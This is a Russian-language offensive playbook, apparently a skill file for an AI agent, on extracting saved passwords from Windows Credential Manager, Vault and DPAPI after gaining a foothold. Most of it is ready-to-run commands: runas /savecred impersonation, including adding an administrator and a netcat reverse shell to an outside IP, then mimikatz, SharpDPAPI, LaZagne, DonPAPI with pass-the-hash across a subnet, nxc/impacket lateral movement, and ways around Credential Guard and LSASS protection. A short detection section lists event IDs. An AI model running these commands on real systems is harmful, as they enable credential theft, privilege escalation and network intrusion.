---
name: "windows-dpapi-credential-manager"
description: "Извлечение учётных данных из Windows Credential Manager, Vault и DPAPI-защищённых хранилищ (Chrome/Edge, RDP, Wi-Fi, OneDrive). Когда после foothold на Windows нужно"
---
# Windows Credential Manager + DPAPI

> Креды, сохранённые пользователем, — быстрый путь к privesc/lateral без эксплойтов. Credential
> Manager хранит доменные пароли, RDP/SMB/облачные креды в зашифрованном Vault.

**Когда применять:** есть shell на Windows (любые права), нужно найти сохранённые пароли.
**Что на выходе:** пароли в plaintext → имперсонация через `runas /savecred` или lateral через
nxc/impacket.

## Где хранится

```
%UserProfile%\AppData\Local\Microsoft\Vault\
%UserProfile%\AppData\Local\Microsoft\Credentials\
%UserProfile%\AppData\Roaming\Microsoft\Vault\
%ProgramData%\Microsoft\Vault\
%SystemRoot%\System32\config\systemprofile\AppData\Roaming\Microsoft\Vault\
```
Файлы: `Policy.vpol` (AES-ключи, защищены DPAPI) + `*.vcrd` (зашифрованные креды). Цепочка:
DPAPI мастер-ключ → расшифровывает AES-ключ из Policy.vpol → расшифровывает .vcrd.

## Фаза 0: перечисление (права обычного юзера)

```cmd
cmdkey /list
```
Типы Target:
- `Domain:interactive=SRV01\user` — доменные креды (цель №1);
- `LegacyGeneric:target=server.example.com` — сетевые ресурсы;
- `WindowsLive:target=virtualapp/...` / `MicrosoftAccount:...` — облако (OneDrive/Azure).

## Фаза 1: имперсонация без пароля

Если есть доменные креды — запускаем процесс от имени этого юзера **без ввода пароля**:
```cmd
runas /savecred /user:SRV01\mcharles cmd
runas /savecred /user:SRV01\mcharles powershell
runas /savecred /user:DOMAIN\admin "net localgroup Administrators lowpriv /add"
runas /savecred /user:DOMAIN\admin "C:\Tools\nc.exe -e cmd.exe 10.10.15.16 4444"
```
Проверка: `whoami`.

## Фаза 2: извлечение plaintext (права администратора)

Mimikatz:
```cmd
mimikatz.exe
privilege::debug
sekurlsa::credman          # креды CredMan из LSASS (пароль plaintext)
```
Ручная расшифровка Vault:
```cmd
dir /s /b %LOCALAPPDATA%\Microsoft\Vault\
mimikatz # dpapi::cred /in:"C:\Users\...\Vault\<GUID>\<file>.vcrd"
```
SharpDPAPI (C#):
```cmd
SharpDPAPI.exe vaults
SharpDPAPI.exe vaults /target:SRV01 /user:DOMAIN\admin /pass:Password123
```
LaZagne (массово: CredMan + браузеры + Wi-Fi):
```cmd
laZagne.exe all
```

## Фаза 3: удалённое извлечение (с Kali)

```bash
# DonPAPI — все DPAPI-секреты (CredMan, Chrome/Edge, RDP, Wi-Fi) по SMB
pip3 install donpapi
donpapi -u admin -p 'Password123' -d DOMAIN 192.168.1.10
donpapi -u admin -H <NTHASH> -d DOMAIN 192.168.1.0/24   # pass-the-hash по подсети
```

## Фаза 4: использовать добытое

```bash
nxc smb 192.168.1.0/24 -u admin -p 'ExtractedPass' --shares
nxc winrm 192.168.1.0/24 -u admin -p 'ExtractedPass' -x whoami
impacket-psexec DOMAIN/admin:'ExtractedPass'@target
```

## Экспорт/импорт (перенос кредов)

```cmd
rundll32 keymgr.dll,KRShowKeyMgr   # GUI → Back Up... → backup.crd
# на другой машине: Restore... → backup.crd → пароль
```

## Обход защиты и детекция

Защита:
- **Credential Guard (VBS)** — изолирует мастер-ключи, `sekurlsa::credman` не даст пароль.
  Проверка: `Get-ComputerInfo | Select-Object DeviceGuardSecurityServicesRunning`.
- **RunAsPPL** — защищает LSASS от дампа (`reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f`).
- **GPO** «Network access: Do not allow storage of passwords and credentials» — запрещает сохранение.

Обход:
- PPL: дамп через kernel-драйвер / `mimidrv`, либо `lsass` дамп через известные техники обхода PPL.
- Если CredMan в памяти недоступен — бери Vault-файлы и DPAPI мастер-ключи оффлайн
  (`dpapi::masterkey` + `dpapi::cred`, или SharpDPAPI с `/pvk`/`/mkfile`).

Детекция (что светит):
- Event ID 4656/4663 (доступ к LSASS/Vault), 4688 (запуск cmdkey/mimikatz).
- Sysmon 10 (ProcessAccess к lsass.exe), 11 (создание .crd/.dmp).
- Подозрительные: `cmdkey /list`, `runas /savecred`, `rundll32 keymgr.dll`.

## Чеклист

Обычный юзер: `cmdkey /list` → `runas /savecred /user:... cmd`.
Админ: `mimikatz sekurlsa::credman` → `dpapi::cred` → SharpDPAPI `vaults` → LaZagne `all`.
Удалённо: `donpapi -u admin -p '...' -d DOMAIN <target>`.

## Связки

- `post-exploit-windows` — общий постэксплойт и сбор инфы.
- `codeby-adpt-ad-pentest` — DPAPI-цепочка browser/CredMan в курсе ADPT (темы 10/11).
- `credential-key-sweep` — собранные пароли гоняем по всем хостам/сервисам.
- `lateral-movement` — использование добытых кредов.
